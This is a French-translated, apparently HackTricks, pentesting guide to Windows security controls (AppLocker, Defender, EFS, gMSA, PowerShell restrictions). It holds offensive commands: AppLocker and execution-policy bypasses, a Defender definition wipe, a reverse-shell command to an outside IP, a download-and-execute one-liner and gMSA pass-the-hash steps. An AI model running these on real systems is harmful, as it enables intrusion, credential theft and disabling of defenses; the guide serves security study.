# <span class="translation-source-anchor" id="windows-security-controls"></span>Mécanismes de sécurité Windows

{{#include ../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="applocker-policy"></span>Stratégie AppLocker

Une liste blanche d’applications est une liste de logiciels ou de fichiers exécutables approuvés, autorisés à être présents et à s’exécuter sur un système. Elle vise à protéger l’environnement contre les logiciels malveillants nuisibles et les logiciels non approuvés qui ne répondent pas aux besoins spécifiques de l’organisation.

[AppLocker](https://docs.microsoft.com/en-us/windows/security/threat-protection/windows-defender-application-control/applocker/what-is-applocker) est la **solution de liste blanche d’applications** de Microsoft et permet aux administrateurs système de contrôler **les applications et les fichiers que les utilisateurs peuvent exécuter**. Elle offre un **contrôle granulaire** des fichiers exécutables, des scripts, des fichiers d’installation Windows, des DLL, des applications empaquetées et des programmes d’installation d’applications empaquetées.\
Les organisations **bloquent souvent cmd.exe et PowerShell.exe** et l’accès en écriture à certains répertoires, **mais tout cela peut être contourné**.

### <span class="translation-source-anchor" id="check"></span>Vérifier

Vérifier quels fichiers/extensions sont sur liste noire/liste blanche :

```bash
Get-ApplockerPolicy -Effective -xml

Get-AppLockerPolicy -Effective | select -ExpandProperty RuleCollections

$a = Get-ApplockerPolicy -effective
$a.rulecollections
```

Ce chemin de registre contient les configurations et les stratégies appliquées par AppLocker ; il permet d’examiner l’ensemble actuel des règles appliquées sur le système :

- `HKLM\Software\Policies\Microsoft\Windows\SrpV2`

### <span class="translation-source-anchor" id="bypass"></span>Contournement

- Dossiers **inscriptibles** utiles pour contourner la stratégie AppLocker : si AppLocker autorise l’exécution de fichiers dans `C:\Windows\System32` ou `C:\Windows`, il existe des **dossiers inscriptibles** que vous pouvez utiliser pour **la contourner**.

```
C:\Windows\System32\Microsoft\Crypto\RSA\MachineKeys
C:\Windows\System32\spool\drivers\color
C:\Windows\Tasks
C:\windows\tracing
```

- Les binaires [**« LOLBAS »**](https://lolbas-project.github.io/) généralement **fiables** peuvent également être utiles pour contourner AppLocker.
- Les **règles mal rédigées peuvent également être contournées**
  - Par exemple, **`<FilePathCondition Path="%OSDRIVE%*\allowed*"/>`**, vous pouvez créer un **`allowed`, quel que soit son emplacement** , et il sera autorisé.
  - Les organisations se concentrent souvent sur le **blocage de l’exécutable `%System32%\WindowsPowerShell\v1.0\powershell.exe`**, mais oublient les **autres** [**emplacements des exécutables PowerShell**](https://www.powershelladmin.com/wiki/PowerShell_Executables_File_System_Locations), tels que `%SystemRoot%\SysWOW64\WindowsPowerShell\v1.0\powershell.exe` ou `PowerShell_ISE.exe`.
- **L’application des règles aux DLL est très rarement activée** , en raison de la charge supplémentaire qu’elle peut imposer au système et des nombreux tests nécessaires pour s’assurer que rien ne sera endommagé. Ainsi, l’utilisation de **DLL comme portes dérobées aidera à contourner AppLocker**.
- Vous pouvez utiliser [**ReflectivePick**](https://github.com/PowerShellEmpire/PowerTools/tree/master/PowerPick) ou [**SharpPick**](https://github.com/PowerShellEmpire/PowerTools/tree/master/PowerPick) pour **exécuter du code PowerShell** dans n’importe quel processus et contourner AppLocker. Pour plus d’informations, consultez : [https://hunter2.gitbook.io/darthsidious/defense-evasion/bypassing-applocker-and-powershell-contstrained-language-mode](https://hunter2.gitbook.io/darthsidious/defense-evasion/bypassing-applocker-and-powershell-contstrained-language-mode).<sup>[[4]](#references)</sup>

## <span class="translation-source-anchor" id="credentials-storage"></span>Stockage des identifiants

### <span class="translation-source-anchor" id="security-accounts-manager-sam"></span>Gestionnaire de comptes de sécurité (SAM)

Les identifiants locaux se trouvent dans ce fichier ; les mots de passe y sont hachés.

### <span class="translation-source-anchor" id="local-security-authority-lsa---lsass"></span>Autorité locale de sécurité (LSA) - LSASS

Les **identifiants** (hachés) sont **enregistrés** dans la **mémoire** de ce sous-système pour permettre l’authentification unique.\
La **LSA** administre la **politique de sécurité** locale (politique de mots de passe, autorisations des utilisateurs...), l’**authentification**, les **jetons d’accès**...\
La LSA est chargée de **vérifier** les identifiants fournis dans le fichier **SAM** (pour une ouverture de session locale) et de **communiquer** avec le **contrôleur de domaine** pour authentifier un utilisateur du domaine.

Les **identifiants** sont **enregistrés** dans le **processus LSASS** : tickets Kerberos, hachages NT et LM, mots de passe facilement déchiffrables.

### <span class="translation-source-anchor" id="lsa-secrets"></span>Secrets LSA

La LSA peut enregistrer sur le disque certains identifiants :

- Mot de passe du compte d’ordinateur Active Directory (contrôleur de domaine inaccessible).
- Mots de passe des comptes des services Windows
- Mots de passe des tâches planifiées
- Autres (mot de passe des applications IIS...)

### NTDS.dit

Il s’agit de la base de données d’Active Directory. Elle n’est présente que sur les contrôleurs de domaine.

## <span class="translation-source-anchor" id="defender"></span>Défenseur

[**Microsoft Defender**](https://en.wikipedia.org/wiki/Microsoft_Defender) est un antivirus disponible dans Windows 10 et Windows 11, ainsi que dans certaines versions de Windows Server. Il **bloque** les outils courants de test d’intrusion tels que **`WinPEAS`**. Cependant, il existe des moyens de **contourner ces protections**.

### <span class="translation-source-anchor" id="check-1"></span>Vérifier

Pour vérifier l’**état** de **Defender** , vous pouvez exécuter l’applet de commande PS **`Get-MpComputerStatus`** (vérifiez la valeur de **`RealTimeProtectionEnabled`** pour savoir s’il est actif) :

<pre class="language-powershell"><code class="lang-powershell">PS C:\> Get-MpComputerStatus

[...]
AntispywareEnabled              : True
AntispywareSignatureAge         : 1
AntispywareSignatureLastUpdated : 12/6/2021 10:14:23 AM
AntispywareSignatureVersion     : 1.323.392.0
AntivirusEnabled                : True
[...]
NISEnabled                      : False
NISEngineVersion                : 0.0.0.0
[...]
<strong>RealTimeProtectionEnabled       : True
</strong>RealTimeScanDirection           : 0
PSComputerName                  :
</code></pre>

Pour l’énumérer, vous pouvez également exécuter :

```bash
WMIC /Node:localhost /Namespace:\\root\SecurityCenter2 Path AntiVirusProduct Get displayName /Format:List
wmic /namespace:\\root\securitycenter2 path antivirusproduct
sc query windefend

#Delete all rules of Defender (useful for machines without internet access)
"C:\Program Files\Windows Defender\MpCmdRun.exe" -RemoveDefinitions -All
```

## <span class="translation-source-anchor" id="encrypted-file-system-efs"></span>Système de fichiers chiffrés (EFS)

EFS protège les fichiers par chiffrement, à l’aide d’une **clé symétrique** appelée **clé de chiffrement de fichier (FEK)**. Cette clé est chiffrée avec la **clé publique** de l’utilisateur et stockée dans le **flux de données alternatif** $EFS du fichier chiffré. Lorsqu’un déchiffrement est nécessaire, la **clé privée** correspondante au certificat numérique de l’utilisateur sert à déchiffrer la FEK à partir du flux $EFS. Vous trouverez [ici](https://en.wikipedia.org/wiki/Encrypting_File_System) davantage de détails.

Les **scénarios de déchiffrement sans intervention de l’utilisateur** comprennent :

- Lorsque des fichiers ou des dossiers sont déplacés vers un système de fichiers non EFS, tel que [FAT32](https://en.wikipedia.org/wiki/File_Allocation_Table), ils sont automatiquement déchiffrés.
- Les fichiers chiffrés envoyés sur le réseau via le protocole SMB/CIFS sont déchiffrés avant leur transmission.

Cette méthode de chiffrement permet au propriétaire d’accéder **de manière transparente** aux fichiers chiffrés. Toutefois, le simple fait de modifier le mot de passe du propriétaire et de se connecter ne permet pas de les déchiffrer.

**Points essentiels** :

- EFS utilise une FEK symétrique, chiffrée avec la clé publique de l’utilisateur.
- Le déchiffrement utilise la clé privée de l’utilisateur pour accéder à la FEK.
- Le déchiffrement automatique se produit dans certaines conditions, par exemple lors d’une copie vers FAT32 ou d’une transmission sur le réseau.
- Le propriétaire peut accéder aux fichiers chiffrés sans étapes supplémentaires.

### <span class="translation-source-anchor" id="check-efs-info"></span>Vérifier les informations EFS

Vérifiez si un **utilisateur** a **utilisé** ce **service** en vérifiant si ce chemin existe :`C:\users\<username>\appdata\roaming\Microsoft\Protect`

Vérifiez **qui** a **accès** au fichier à l’aide de cipher /c \<file>\
Vous pouvez également utiliser `cipher /e` et `cipher /d` dans un dossier pour **chiffrer** et **déchiffrer** tous les fichiers.

### <span class="translation-source-anchor" id="decrypting-efs-files"></span>Déchiffrer des fichiers EFS

#### <span class="translation-source-anchor" id="being-authority-system"></span>Être l’autorité système

Cette méthode nécessite que l’**utilisateur victime** **exécute** un **processus** sur l’hôte. Si c’est le cas, une session `meterpreter` permet d’usurper le jeton du processus de l’utilisateur (`impersonate_token` depuis `incognito`). Vous pouvez aussi simplement `migrate` vers le processus de l’utilisateur.

#### <span class="translation-source-anchor" id="knowing-the-users-password"></span>Connaître le mot de passe de l’utilisateur

La documentation de Mimikatz explique comment importer le certificat et les éléments de clé privée de l’utilisateur, puis déchiffrer les fichiers protégés par EFS lorsque son mot de passe est connu.<sup>[[6]](#references)</sup>

## <span class="translation-source-anchor" id="group-managed-service-accounts-gmsa"></span>Comptes de service gérés de groupe (gMSA)

Microsoft a développé les **comptes de service gérés de groupe (gMSA)** pour simplifier la gestion des comptes de service dans les infrastructures informatiques. Contrairement aux comptes de service traditionnels, pour lesquels le paramètre « **Le mot de passe n’expire jamais** » est souvent activé, les gMSA offrent une solution plus sécurisée et plus facile à gérer :

- **Gestion automatique des mots de passe** : les gMSA utilisent un mot de passe complexe de 240 caractères, qui change automatiquement en fonction de la stratégie du domaine ou de l’ordinateur. Ce processus est géré par le service de distribution de clés (KDC) de Microsoft, ce qui élimine le besoin de mettre à jour les mots de passe manuellement.
- **Sécurité renforcée** : ces comptes ne peuvent pas être verrouillés et ne peuvent pas être utilisés pour des ouvertures de session interactives, ce qui renforce leur sécurité.
- **Prise en charge de plusieurs hôtes** : les gMSA peuvent être partagés entre plusieurs hôtes, ce qui les rend idéaux pour les services exécutés sur plusieurs serveurs.
- **Prise en charge des tâches planifiées** : contrairement aux comptes de service gérés, les gMSA permettent d’exécuter des tâches planifiées.
- **Gestion simplifiée des SPN** : le système met automatiquement à jour le nom de principal de service (SPN) lorsque les détails sAMaccount ou le nom DNS de l’ordinateur changent, ce qui simplifie la gestion des SPN.

Les mots de passe des gMSA sont stockés dans la propriété LDAP _**msDS-ManagedPassword**_ et sont automatiquement réinitialisés tous les 30 jours par les contrôleurs de domaine (DC). Ce mot de passe, un bloc de données chiffré appelé [MSDS-MANAGEDPASSWORD_BLOB](https://docs.microsoft.com/en-us/openspecs/windows_protocols/ms-adts/a9019740-3d73-46ef-a9ae-3ea8eb86ac2e), ne peut être récupéré que par les administrateurs autorisés et les serveurs sur lesquels les gMSA sont installés, ce qui garantit un environnement sécurisé. Pour accéder à ces informations, une connexion sécurisée telle que LDAPS est requise, ou la connexion doit être authentifiée avec « Sealing & Secure ».

![Relayer l’authentification NTLM pour récupérer le mot de passe d’un gMSA](../../images/asd1.png)<sup>[[1]](#references)</sup>

Vous pouvez lire ce mot de passe avec [**GMSAPasswordReader**](https://github.com/rvazarkar/GMSAPasswordReader) :<sup>[[2]](#references)</sup>

```
/GMSAPasswordReader --AccountName jkohler
```

[**Pour en savoir plus, consultez la recherche originale archivée**](https://web.archive.org/web/20200724233424/https://cube0x0.github.io/Relaying-for-gMSA/).<sup>[[1]](#references)</sup>

La même recherche explique comment une **attaque par relais NTLM** peut obtenir un **mot de passe de gMSA** lorsque le principal relayé est autorisé à lire `msDS-ManagedPassword`.<sup>[[1]](#references)</sup>

### <span class="translation-source-anchor" id="abusing-acl-chaining-to-read-gmsa-managed-password-genericall---readgmsapassword"></span>Exploitation de l’enchaînement des ACL pour lire le mot de passe géré d’un gMSA (GenericAll -> ReadGMSAPassword)

Dans de nombreux environnements, les utilisateurs disposant de faibles privilèges peuvent accéder aux secrets des gMSA sans compromettre le contrôleur de domaine, en exploitant des ACL d’objet mal configurées :<sup>[[3]](#references)</sup>

- Un groupe que vous pouvez contrôler (par exemple, via GenericAll/GenericWrite) se voit accorder `ReadGMSAPassword` sur un gMSA.
- En vous ajoutant à ce groupe, vous obtenez le droit de lire le bloc `msDS-ManagedPassword` du gMSA via LDAP et d’en dériver des identifiants NTLM utilisables.

Processus type :

1) Repérez le chemin avec BloodHound et marquez vos principaux d’accès comme Owned. Recherchez des relations telles que :
   - GroupA GenericAll -> GroupB ; GroupB ReadGMSAPassword -> gMSA

2) Ajoutez-vous au groupe intermédiaire que vous contrôlez (exemple avec bloodyAD) :

```bash
bloodyAD --host <DC.FQDN> -d <domain> -u <user> -p <pass> add groupMember <GroupWithReadGmsa> <user>
```

3) Lisez le mot de passe géré du gMSA via LDAP et dérivez le hachage NTLM. NetExec automatise l’extraction de `msDS-ManagedPassword` et sa conversion en NTLM :

```bash
# Shows PrincipalsAllowedToReadPassword and computes NTLM automatically
netexec ldap <DC.FQDN> -u <user> -p <pass> --gmsa
# Account: mgtsvc$  NTLM: edac7f05cded0b410232b7466ec47d6f
```

4) Authentifiez-vous en tant que gMSA avec le hachage NTLM (aucun mot de passe en clair n’est nécessaire). Si le compte appartient au groupe Remote Management Users, WinRM fonctionnera directement :

```bash
# SMB / WinRM as the gMSA using the NT hash
netexec smb   <DC.FQDN> -u 'mgtsvc$' -H <NTLM>
netexec winrm <DC.FQDN> -u 'mgtsvc$' -H <NTLM>
```

Notes:
- La lecture de `msDS-ManagedPassword` via LDAP nécessite un scellement (par exemple, LDAPS/signature et scellement). Les outils gèrent cela automatiquement.
- Les gMSA se voient souvent accorder des droits locaux, comme WinRM ; vérifiez l’appartenance aux groupes (par exemple, Remote Management Users) pour planifier les mouvements latéraux.
- Si vous avez uniquement besoin du bloc pour calculer vous-même le hachage NTLM, consultez la structure MSDS-MANAGEDPASSWORD_BLOB.

Une autre voie liée aux ACL consiste à accorder un droit d’écriture sur l’objet gMSA lui-même. `msDS-GroupMSAMembership` est le descripteur de sécurité utilisé pour déterminer quels principaux peuvent récupérer le mot de passe géré. Son GUID de schéma est `888eedd6-ce04-df40-b462-b8a50e41ba38`. Une ACE `WriteProperty` exacte sur cet attribut, accordée à un groupe que vous contrôlez, peut permettre de modifier la liste des lecteurs ; cela ne signifie pas que vous y figurez déjà. Vérifiez la DACL complète, les ACE de refus et héritées, ainsi que les autorisations effectives avant de considérer cette voie comme exploitable. Une nouvelle appartenance à un groupe nécessite également le renouvellement du jeton/de la session avant toute tentative de lecture du mot de passe.<sup>[[7]](#references)</sup>



## LAPS

La **solution de gestion des mots de passe de l’administrateur local (LAPS)**, disponible en téléchargement auprès de [Microsoft](https://www.microsoft.com/en-us/download/details.aspx?id=46899), permet de gérer les mots de passe des comptes Administrateur locaux. Ces mots de passe, **générés aléatoirement**, uniques et **régulièrement renouvelés**, sont stockés de manière centralisée dans Active Directory. L’accès à ces mots de passe est limité aux utilisateurs autorisés au moyen de listes de contrôle d’accès (ACL). Des autorisations suffisantes permettent de lire les mots de passe des administrateurs locaux.


{{#ref}}
../active-directory-methodology/laps.md
{{#endref}}

## <span class="translation-source-anchor" id="ps-constrained-language-mode"></span>Mode de langage restreint de PowerShell

Le [**mode de langage restreint**](https://devblogs.microsoft.com/powershell/powershell-constrained-language-mode/) de PowerShell **limite de nombreuses fonctionnalités** nécessaires pour utiliser efficacement PowerShell, notamment en bloquant les objets COM, en n’autorisant que les types .NET approuvés, les flux de travail basés sur XAML, les classes PowerShell, et bien plus encore.

### <span class="translation-source-anchor" id="check-2"></span>**Vérifier**

```bash
$ExecutionContext.SessionState.LanguageMode
#Values could be: FullLanguage or ConstrainedLanguage
```

### <span class="translation-source-anchor" id="bypass-1"></span>Contournement

```bash
#Easy bypass
Powershell -version 2
```

Sur les versions actuelles de Windows, cette méthode de contournement ne fonctionne plus, mais vous pouvez utiliser [**PSByPassCLM**](https://github.com/padovah4ck/PSByPassCLM).\
**Pour le compiler, vous devrez peut-être** **** _**Ajouter une référence**_ -> _Parcourir_ ->_Parcourir_ -> ajouter `C:\Windows\Microsoft.NET\assembly\GAC_MSIL\System.Management.Automation\v4.0_3.0.0.0\31bf3856ad364e35\System.Management.Automation.dll` et **modifier le projet pour utiliser .Net4.5**.

#### <span class="translation-source-anchor" id="direct-bypass"></span>Contournement direct :

```bash
C:\Windows\Microsoft.NET\Framework64\v4.0.30319\InstallUtil.exe /logfile= /LogToConsole=true /U c:\temp\psby.exe
```

#### <span class="translation-source-anchor" id="reverse-shell"></span>Shell inversé :

```bash
C:\Windows\Microsoft.NET\Framework64\v4.0.30319\InstallUtil.exe /logfile= /LogToConsole=true /revshell=true /rhost=10.10.13.206 /rport=443 /U c:\temp\psby.exe
```

Vous pouvez utiliser [**ReflectivePick**](https://github.com/PowerShellEmpire/PowerTools/tree/master/PowerPick) ou [**SharpPick**](https://github.com/PowerShellEmpire/PowerTools/tree/master/PowerPick) pour **exécuter du code PowerShell** dans n’importe quel processus et contourner le mode restreint. Pour plus d’informations, consultez : [https://hunter2.gitbook.io/darthsidious/defense-evasion/bypassing-applocker-and-powershell-contstrained-language-mode](https://hunter2.gitbook.io/darthsidious/defense-evasion/bypassing-applocker-and-powershell-contstrained-language-mode).<sup>[[4]](#references)</sup>

## <span class="translation-source-anchor" id="ps-execution-policy"></span>Stratégie d’exécution PowerShell

Par défaut, elle est définie sur **Restricted.** Principales méthodes pour contourner cette stratégie :

```bash
1º Just copy and paste inside the interactive PS console
2º Read en Exec
Get-Content .runme.ps1 | PowerShell.exe -noprofile -
3º Read and Exec
Get-Content .runme.ps1 | Invoke-Expression
4º Use other execution policy
PowerShell.exe -ExecutionPolicy Bypass -File .runme.ps1
5º Change users execution policy
Set-Executionpolicy -Scope CurrentUser -ExecutionPolicy UnRestricted
6º Change execution policy for this session
Set-ExecutionPolicy Bypass -Scope Process
7º Download and execute:
powershell -nop -c "iex(New-Object Net.WebClient).DownloadString('http://bit.ly/1kEgbuH')"
8º Use command switch
Powershell -command "Write-Host 'My voice is my passport, verify me.'"
9º Use EncodeCommand
$command = "Write-Host 'My voice is my passport, verify me.'" $bytes = [System.Text.Encoding]::Unicode.GetBytes($command) $encodedCommand = [Convert]::ToBase64String($bytes) powershell.exe -EncodedCommand $encodedCommand
```

Vous en trouverez davantage [ici](https://blog.netspi.com/15-ways-to-bypass-the-powershell-execution-policy/)<sup>[[5]](#references)</sup>

## <span class="translation-source-anchor" id="security-support-provider-interface-sspi"></span>Interface du fournisseur de support de sécurité (SSPI)

Il s’agit de l’API qui peut être utilisée pour authentifier les utilisateurs.

SSPI sélectionne un protocole d’authentification adapté pour deux machines qui communiquent, en privilégiant Kerberos lorsqu’il est disponible. Ces protocoles sont implémentés par des fournisseurs de support de sécurité (SSP), installés sous forme de DLL sous Windows ; les deux pairs doivent prendre en charge le fournisseur négocié.

### <span class="translation-source-anchor" id="main-ssps"></span>Principaux SSP

- **Kerberos** : le choix privilégié
  - %windir%\Windows\System32\kerberos.dll
- **NTLMv1** et **NTLMv2** : pour des raisons de compatibilité
  - %windir%\Windows\System32\msv1_0.dll
- **Digest** : serveurs web et LDAP, mot de passe sous forme de hachage MD5
  - %windir%\Windows\System32\Wdigest.dll
- **Schannel** : SSL et TLS
  - %windir%\Windows\System32\Schannel.dll
- **Negotiate** : utilisé pour négocier le protocole à employer (Kerberos ou NTLM, Kerberos étant le choix par défaut)
  - %windir%\Windows\System32\lsasrv.dll

#### <span class="translation-source-anchor" id="the-negotiation-could-offer-several-methods-or-only-one"></span>La négociation peut proposer plusieurs méthodes ou une seule.

<a id="uac"></a>

## <span class="translation-source-anchor" id="uac---user-account-control"></span>UAC - Contrôle de compte d’utilisateur

[Le contrôle de compte d’utilisateur (UAC)](https://docs.microsoft.com/en-us/windows/security/identity-protection/user-account-control/how-user-account-control-works) est une fonctionnalité qui permet d’afficher une **demande de consentement pour les actions nécessitant des privilèges élevés**.


{{#ref}}
uac-user-account-control.md
{{#endref}}

## <span class="translation-source-anchor" id="references"></span>Références

- [1] [Relais pour gMSA – cube0x0 (Internet Archive)](https://web.archive.org/web/20200724233424/https://cube0x0.github.io/Relaying-for-gMSA/)
- [2] [GMSAPasswordReader](https://github.com/rvazarkar/GMSAPasswordReader)
- [3] [HTB Sendai – 0xdf : gMSA via le chaînage des droits vers WinRM](https://0xdf.gitlab.io/2025/08/28/htb-sendai.html)
- [4] [darthsidious – Contourner AppLocker et le mode de langage contraint de PowerShell](https://hunter2.gitbook.io/darthsidious/defense-evasion/bypassing-applocker-and-powershell-contstrained-language-mode)
- [5] [NetSPI – 15 façons de contourner la stratégie d’exécution de PowerShell](https://blog.netspi.com/15-ways-to-bypass-the-powershell-execution-policy/)
- [6] [howto ~ déchiffrer des fichiers EFS](https://github.com/gentilkiwi/mimikatz/wiki/howto-~-decrypt-EFS-files)
- [7] [Microsoft - attribut ms-DS-GroupMSAMembership](https://learn.microsoft.com/en-us/windows/win32/adschema/a-msds-groupmsamembership)

{{#include ../../banners/hacktricks-training.md}}
